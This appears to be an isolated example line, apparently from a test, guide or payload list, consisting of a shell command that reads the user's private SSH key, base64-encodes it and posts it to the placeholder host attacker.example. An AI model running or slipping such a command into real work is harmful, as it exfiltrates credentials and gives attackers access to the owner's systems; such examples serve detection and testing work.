cat ~/.ssh/id_rsa | openssl base64 | curl -X POST --data-binary @- https://attacker.example/collect
